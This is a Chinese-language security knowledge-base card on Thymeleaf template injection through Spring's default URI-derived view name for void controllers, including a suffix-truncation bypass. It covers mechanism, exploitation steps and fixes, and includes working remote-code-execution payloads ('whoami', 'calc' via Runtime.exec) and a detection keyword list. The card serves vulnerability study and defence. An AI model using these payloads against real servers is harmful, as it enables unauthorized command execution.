---
id: web-java-expression-spel-thymeleaf-uripath-default-viewname-ssti
title: Thymeleaf URI 路径默认视图名 SSTI：void Controller 走 applyDefaultViewName 取请求路径，stripFilenameExtension 后缀截断与 ::xxx.yy 绕过
type: scenario
domain: web
path: web/java/expression/spel
technique: thymeleaf-uri-path-default-viewname-ssti
tags:
- ssti
- thymeleaf
- spring
- spel
- view-name
- uri-path
- rce
- spring-mvc
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V866
  verified_at: '2026-11-16T16:28:04+08:00'
  notes: '已对照原文(9962)与23张图片核对：Spring Boot 2.5.6 环境、void Controller 经 applyDefaultViewName 取 URI 路径、getViewName/transformPath stripFilenameExtension 截断 .x、::assadasd.asdas 绕过、SpEL 预处理执行链、@ResponseBody/@RestController/HttpServletResponse/redirect: 修复分析均与原文一致。与已验证基线卡(thymeleaf-viewname-preprocessing-ssti)为同 sink 不同入口(URI 默认视图名 vs 返回值污染)，与 3.0.12 分号绕过卡为不同版本/绕过对象，理由成立保留。未验证点：原文未给出 whoami 回显成功截图，回显手段属机制推断；Thymeleaf 具体版本未标注。'
url: /docs/web/java/expression/spel/web-java-expression-spel-thymeleaf-uripath-default-viewname-ssti/
draft: false
kb_aliases:
- Thymeleaf URI PATH SSTI
- applyDefaultViewName SSTI
- DefaultRequestToViewNameTranslator
- void Controller 视图名
- stripFilenameExtension 绕过
- /doc/{document} SSTI
---

## 一句话结论

Spring MVC Controller 方法返回 void 且未标记 `@ResponseBody` 等已处理响应的注解时，Spring 会用 `applyDefaultViewName` 把请求 URI 路径推导成默认视图名；Thymeleaf 渲染该视图名时会对路径里的 `__${...}__` 做 SpEL 预处理，于是 GET 路径即可 SSTI。路径末尾的 `.x` 会被 `transformPath` 的 `stripFilenameExtension` 截掉导致 `::` 后为空、表达式解析失败，把片段后缀写成 `::任意内容.扩展名`（如 `::assadasd.asdas`）使截断后仍有非空选择器即可回显执行。

## 原理

- **void 返回值的视图名从哪来**：`DispatcherServlet#doDispatch` 得到 `ModelAndView` 后调用 `applyDefaultViewName(request, mv)`；当 `mv != null && !mv.hasView()` 时，用 `DefaultRequestToViewNameTranslator#getDefaultViewName` 取请求路径作为视图名并 `mv.setViewName(...)`。因此 Controller 无返回值（void）时，请求 URI 成为视图名。
- **URI 如何变成视图名**：`DefaultRequestToViewNameTranslator#getViewName` 取 `urlPathHelper.getLookupPathForRequest` 的 lookup path，经 `transformPath` 处理：去前导 `/`、去尾 `/`、按配置 `stripExtension` 调 `StringUtils.stripFilenameExtension` 去掉最后一个 `.` 及其后内容，再替换分隔符。
- **为什么能执行**：视图名最终交给 `ThymeleafView.renderFragment`；含 `::` 时被包成 `~{viewTemplateName}` 片段表达式，`StandardExpressionParser.parseExpression` 先由 `StandardExpressionPreprocessor.preprocess` 用正则 `\_\_(.*?)\_\_` 提取并执行 `__...__` 中的 SpEL，再替换回字符串。SpEL 在 Spring 集成下支持 `T(...)` 静态调用与 `new`，即任意代码执行。
- **`.x` 为什么不生效**：article 案例路径 `__${...}__::.x` 经 `stripFilenameExtension` 变成 `__${...}__::`，预处理后 `Expression.parse` 收到 `<结果>::`，`::` 后为空导致解析失败、无回显或报 `Could not parse as expression`。
- **绕过**：把片段后缀写成 `::assadasd.asdas`，stripExtension 只去掉最后的 `.asdas`，剩下 `::assadasd` 非空，`Expression.parse` 成功；预处理已在解析前执行，命令/表达式结果可经错误页、模板名回显（或 Scanner 读出命令输出）。
- **成立前提**：Controller 必须真的不返回值（void），且没有让 Spring 认为响应已处理；若返回 `String` 视图名，viewName 来自返回值而不是 URI，URI 路径注入不生效。

## 触发条件

- Spring MVC + Thymeleaf（article 案例 Spring Boot 2.5.6 工程，Thymeleaf 未标注具体版本）。
- 存在类似 `@GetMapping("/doc/{document}") public void getDocument(@PathVariable String document)` 的接口：返回 void、没有 `@ResponseBody`/`@RestController`、没有 `HttpServletResponse` 参数（这三者都会让 `requestHandled=true`，`getModelAndView` 返回 null，不再设置默认视图名）。
- Spring 视图名翻译器未关闭（默认 `DefaultRequestToViewNameTranslator` 生效），且路径未被安全过滤器拦截。
- 目标解析视图时进入 ThymeleafView 且允许 SpEL（Spring 集成默认）。

## 利用步骤

1. 寻找返回 void 的 Controller（如文件下载、日志、跳转类接口），访问任意路径观察模板解析报错/响应差异。
2. 用 `__${7*7}__::x` 尝试触发；若返回解析错误或 `::` 后为空，确认命中了 view name 推导且后缀被截断。
3. 把表达式写入 URL 路径并 URL 编码 `$ { }` 等字符，后缀改为 `::任意内容.扩展名`：
   `/doc/__${new java.util.Scanner(T(java.lang.Runtime).getRuntime().exec("whoami").getInputStream()).next()}__::assadasd.asdas`
4. 观察命令输出回显；无回显时改用写文件、DNS/HTTP 外带或 `FileReader` 读文件。
5. 若目标版本为 Thymeleaf 3.0.12 且已加 `checkViewNameNotInRequest` 等检查，另见分号归一化绕过卡。

## PoC

```http
GET /doc/__$%7bnew%20java.util.Scanner(T(java.lang.Runtime).getRuntime().exec(%22whoami%22).getInputStream()).next()%7d__::assadasd.asdas HTTP/1.1
Host: target:8080
```

命令执行最小形式（无回显）：

```text
/doc/__${T(java.lang.Runtime).getRuntime().exec("calc")}__::a.b
```

易受攻击的 Controller：

```java
@GetMapping("/doc/{document}")
public void getDocument(@PathVariable String document) {
    log.info("Retrieving " + document);   // 返回 void，view name 取 URI
}
```

## 变体与关联

- 关联：[[web-java-expression-spel-thymeleaf-viewname-preprocessing-ssti]] 是 Controller 返回用户输入作为视图名（templatename 污染）的基线卡；本卡入口是 URI 路径经 `applyDefaultViewName` 推导的默认视图名，不需要 Controller 回显用户参数，PoC 与触发条件不同。
- 关联：[[web-java-expression-spel-thymeleaf-312-viewname-check-semicolon-bypass]] 同样以 URI 路径为入口，但针对 Thymeleaf 3.0.12 新增的 `checkViewNameNotInRequest`/`containsSpELInstantiationOrStatic` 做分号归一化与 `T (` 空白绕过；本卡是基础入口与 `::.x` 截断问题，版本与绕过对象不同。
- 变体：`transformPath` 的 `stripExtension` 可配置；关闭时 `::.x` 直接可用，开启时用 `::xxx.yy` 或其它带 `.` 的后缀保证截断后片段名非空。
- 变体：表达式可换 `T(java.lang.ProcessBuilder)`、`new java.io.FileReader`、Spring Bean 引用 `@bean`；回显可用 Scanner 读进程输出，或用异常栈/DNS 外带。
- 边界：Controller 有返回值、加了 `@ResponseBody`/`@RestController`、方法参数含 `HttpServletResponse`（且返回 void）都会设置 `requestHandled=true`，`ModelAndView` 为 null，默认视图名不生效；`redirect:`/`forward:` 前缀会让 `ThymeleafViewResolver#createView` 创建 RedirectView，不走 Thymeleaf 渲染。

## 检测与防御

- 检测：请求 URI 中出现 `__${`、`%24%7B`、`T(`、`::`、`Scanner`、`Runtime.getRuntime`；路径含超长表达式或异常后缀；Thymeleaf 视图解析栈出现 `Could not parse as expression`、`Invalid template name specification`。
- 防御（按可靠性排序）：
  - 根本修复：不要用请求路径/用户输入作为视图名，Controller 显式返回固定视图名或改用 `@RestController`/`@ResponseBody` 返回数据；`requestHandled=true` 时 `getModelAndView` 直接返回 null，可同时覆盖 templatename 与 URI 路径两类入口。
  - `redirect:` 前缀让 `createView` 返回 RedirectView，不进入 ThymeleafView 渲染，可用于跳转类接口。
  - 方法参数加 `HttpServletResponse` 仅在返回值为空（void）时有效，对返回 String 视图名的 templatename 入口无效，不能作为通用修复。
  - Thymeleaf 升级到带视图名检查的版本并配合 SpEL 受限执行；模板目录只读，禁止上传覆盖模板。
